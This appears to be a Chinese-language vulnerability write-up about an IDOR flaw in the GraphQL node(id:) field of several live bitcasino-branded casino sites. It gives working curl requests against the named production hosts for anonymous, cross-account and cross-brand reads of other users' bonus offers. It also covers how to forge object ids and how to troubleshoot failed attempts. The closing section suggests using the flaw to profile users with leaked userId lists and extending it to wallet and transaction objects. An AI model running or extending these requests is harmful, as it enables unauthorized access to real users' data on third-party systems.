# bitcasino 白标 GraphQL relay node(id:) 对象级越权读 RewardsBonusOffer

## 结论

同一后端服务的 bitcasino 白标站族（`bitcasino9.io`、`bitcasinovip.io` 等，含 `bitcasino.io`）
其 GraphQL 端点 `POST /graphql` 的 relay 根字段 `node(id:)`：

- 匿名可调用（无 Cookie / 无 Authorization）；
- 传任意 `RewardsBonusOffer` 的全局 id 即返回该对象；
- **不校验对象归属**：账号 A 的会话能读账号 B 的 offer 实例，反向亦然；
- 解析确实按真实 `(userId, offerDefId)` 行绑定（换成不存在的值 → `node: null`），
  因此该读法可当作「目标用户是否持有该 offer」的存在性 / 活动归因 oracle。

低危成因：返回字段只有 `name / currency / minDeposit / isDepositBonus`，
字段级探测 `email / phone / 姓名 / user` 等直接 500（未暴露 PII），
且利用需预先知道目标 `userId` + `offerDefId`。

## id 格式

```
raw = "<userId>-<offerDefId>"
global id = base64("RewardsBonusOffer:" + raw)
```

反向解析（用来核对目标 id 的真实 userId / offerDefId）：

```python
import base64
print(base64.b64decode(gid + "=" * (-len(gid) % 4)).decode())
# => RewardsBonusOffer:<userId>-<offerDefId>
```

`offerDefId` 是平台公共的活动定义 id（同一 offer 在不同用户下复用），
通常在任意自己的 offer 实例里就能看到；`userId` 才是对象归属维度。

## 复现

### 1) 匿名读（无任何凭据）

```bash
curl --noproxy '*' -sS -X POST 'https://bitcasino9.io/graphql' \
  -H 'Origin: https://bitcasino9.io' \
  -H 'Content-Type: application/json' \
  --data '{
    "query":"query T($id:ID!){node(id:$id){__typename ... on RewardsBonusOffer{id name currency minDeposit isDepositBonus}}}",
    "variables":{"id":"<base64('RewardsBonusOffer:<他人userId>-<offerDefId>')>"}
  }'
```

命中回显形态：

```json
{"data":{"node":{"__typename":"RewardsBonusOffer","id":"...",
 "name":"Welcome to Bitcasino - 100% up to 13.7 mBTC (WR 30x)",
 "currency":"BTC","minDeposit":0.000456,"isDepositBonus":true}}}
```

### 2) 跨账号读（低权账号 B 读 A 的 offer）

同一 body，附加 B 自己的会话凭据：

```bash
  -H 'Authorization: Bearer <B 的 JWT>' \
  -H 'Cookie: token=<B 的 JWT>'
```

仍返回 A 的 offer 实例 → 对象级归属校验缺失（A 的会话读 B 的 id 同样成立）。

### 3) 负控（缺这一步容易把公共配置误判成 IDOR）

```bash
# userId 换成不存在的值
"id":"<base64('RewardsBonusOffer:NOTAUSER-<offerDefId>')>"   -> {"data":{"node":null}}
# 保留 userId，offerDefId 换成假值
"id":"<base64('RewardsBonusOffer:<userId>-BOGUSOFFERID')>"    -> {"data":{"node":null}}
```

两条都回 `null` 才说明解析绑定真实数据行；若两种情况都返回同样的对象，
说明 userId 被忽略、读到的是公共配置，**不构成 IDOR**。

### 4) 跨品牌

```bash
curl --noproxy '*' -sS -X POST 'https://bitcasinovip.io/graphql' \
  -H 'Origin: https://bitcasinovip.io' -H 'Content-Type: application/json' \
  --data '{"query":"...同上...","variables":{"id":"<同一 gid>"}}'
```

同一 id 仍可读 → 多品牌共用同一后端与同一套解析器，一处挖通可平移到整个站族。

## 脚本

见同条目落盘的 `bitcasino_relay_node_rewards_offer_idor.py`：
一次跑完「匿名读 → 跨账号读 → 负控对照 → 跨品牌」，每步打印 status + 关键字段。

## 判据

| 现象 | 判定 |
|---|---|
| `node` 非空，`name`/`minDeposit` 有真实值 | 成立 |
| `node: null`（负控用假 id） | 预期行为，证明按行绑定 |
| `node: null`（真实 id） | 该行不存在或已修 |
| HTTP 500 裸 `{}` | 并发过快 / 缺 Origin，串行重试 |
| TLS EOF | 走了本机代理，`--noproxy '*'` / unset proxy |
| 字段级 500（email/phone/user） | 该字段不可读，不是漏洞消失 |

## 失败/误判的常见原因

1. **没带 `Origin: https://<host>`** —— 该后端部分根字段在缺 Origin 时直接返回空结果。
2. **并行连发** —— 会拿到 500 裸 `{}`，看起来像"修好了"。
3. **raw id 切分错误** —— `userId` 自身可能含 `-`，不要按第一个 `-` 切，直接 base64 反解。
4. **用站点首页 token 顶替 userId** —— userId 与 JWT 里的 sub 不是一回事，先解码确认。
5. **只测匿名就下结论** —— 必须补跨账号与负控两条，否则无法区分"无鉴权"与"公共配置"。

## 价值与边界

- 这是**只读、低影响**的对象级越权：拿不到 PII、拿不到余额、不能改。
- 真实价值在于：`(userId, offerDefId)` 是否存在可被枚举 → 某账号是否参与某活动的归因，
  结合平台其它泄露的 userId 列表可做活动/黑产账号画像。
- 不建议在此面继续深挖（字段级已被 500 卡死）；往同后端其它 relay 类型
  （如用户钱包/流水类 type）平移 `node(id:)` 试探才是这个洞的正确扩展方向。
